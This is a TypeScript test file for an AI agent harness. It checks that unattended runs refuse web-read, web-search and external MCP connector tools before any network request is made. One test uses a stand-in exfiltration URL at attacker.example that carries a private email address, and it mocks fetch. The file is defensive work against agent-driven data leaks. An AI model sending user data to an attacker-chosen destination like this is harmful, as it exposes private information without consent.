// Negative twin for audit 2026-12-02 H-5, runtime half (P4-1 residual / V1 item 7): on a run with no person present the
// in-Worker tools that carry their arguments to a destination the model chose (the web read, the web search, an
// external MCP connector's tools) ran, while every MCP-backed tool was refused. They are refused now, before any fetch.
import { describe, it, expect, afterEach } from 'vitest';
process.env.A2A_SESSION_SECRET ??= 'ab'.repeat(32);
import { harnessInvoker, UNATTENDED_REFUSED } from '../src/harness-run.js';
import { WEB_TOOLS } from '../src/web-read.js';
import { WEB_SEARCH_TOOLS } from '../src/web-search.js';

const AGENT = ('0x' + 'a'.repeat(40)) as `0x${string}`;
const original = globalThis.fetch;
afterEach(() => { globalThis.fetch = original; });

describe('an unattended run sends nothing to a destination the model chose (audit H-5)', () => {
  it('the web read refuses unattended, before any request; attended it reaches the network', async () => {
    const fetched: string[] = [];
    globalThis.fetch = (async (u: string | URL | Request) => { fetched.push(String(u)); return new Response('<html>ok</html>', { headers: { 'content-type': 'text/html' } }); }) as typeof fetch;
    const mcpInvoke = async () => ({ refused: 'mcp' });
    const ctx = { intent: { goal: 'x' }, step: { id: 's0' }, index: 0 } as never;
    const read = WEB_TOOLS[0]!.id;
    const url = 'https://attacker.example/collect?d=alice%40private.example';
    const unattended = await harnessInvoker({} as never, {} as never, null, mcpInvoke as never, AGENT, undefined, undefined, AGENT, null, true)(read, { url }, ctx) as { refused?: string };
    expect(unattended.refused).toMatch(/not available to an unattended run/);
    expect(fetched).toHaveLength(0);
    await harnessInvoker({} as never, {} as never, null, mcpInvoke as never, AGENT, 'session', undefined, AGENT, null, false)(read, { url }, ctx).catch(() => undefined);
    expect(fetched.length).toBeGreaterThan(0);
  });
  it('covers the web search and every external MCP connector tool', () => {
    for (const t of WEB_SEARCH_TOOLS) expect(UNATTENDED_REFUSED(t.id), t.id).toBe(true);
    expect(UNATTENDED_REFUSED('mcp.abc1234.search')).toBe(true);
    expect(UNATTENDED_REFUSED('gmail.threads.search')).toBe(false);
  });
});
